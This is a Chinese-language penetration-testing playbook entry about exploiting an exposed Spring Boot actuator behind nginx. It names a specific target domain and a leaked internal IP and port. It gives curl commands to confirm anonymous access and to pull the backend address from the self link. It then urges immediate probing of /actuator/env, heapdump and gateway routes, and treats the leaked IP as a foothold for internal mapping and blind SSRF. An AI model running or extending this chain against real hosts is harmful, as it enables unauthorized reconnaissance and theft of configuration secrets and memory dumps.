## 前置条件
- 目标为 nginx 反代后接的 Spring Boot 2/3 应用，actuator 挂在根上下文 `/actuator`，无需任何凭据/Cookie/Token。
- 公网可达目标（实测为 `https://test-opsapidocument.devadcs01.top`）。

## 请求 / 命令（只读 GET）
```bash
curl -sk https://<target>/actuator -H 'User-Agent: <任意UA>'
curl -sk https://<target>/actuator/health
# 对照组：证明 200 非全站拦截层伪造
curl -sk -o /dev/null -w '%{http_code}\n' https://<target>/            # 应 404
curl -sk -o /dev/null -w '%{http_code}\n' https://<target>/v3/api-docs # 应 401
```

## 判据
1. `GET /actuator` → 200，`Content-Type: application/vnd.spring-boot.actuator.v3+json`（v3 世代指纹）。
2. body 中 `_links.self.href` 指向 `http://<内网/云内IP>:<端口>/actuator` —— 这就是泄露点：网关未改写 X-Forwarded-Host/Proto 时，actuator 会把后端自认地址（私网/云内 IP + 端口）原样回显。
3. `GET /actuator/health` → 200 `{"status":"UP"}` 匿名可读。
4. 对照组成立：`GET /` → 404（非全站 200 兜底 SPA），`GET /v3/api-docs` → 401 `Basic realm="Restricted Area"`（文档面有鉴权），证明 `/actuator` 的 200 是真实放行，且 actuator 与 swagger 鉴权策略不一致。

## 价值与后续
- 泄露的内网 IP:端口（实测 54.169.220.9:9000）可用于内网拓扑测绘、SSRF 盲打坐标、探测同内网其它服务。
- 立即追加探测更高危端点：`/actuator/env`、`/actuator/heapdump`、`/actuator/gateway/routes`、`/actuator/mappings`、`/actuator/prometheus`。

## 失败常见原因
- 返回 404/401：actuator 未暴露或已在网关层鉴权，停止本链。
- self.href 为公网域名或 127.0.0.1：网关已正确改写 X-Forwarded 头，无泄露价值。
- 返回大 HTML：是 SPA 兜底 200，非真实 actuator JSON，注意区分 Content-Type。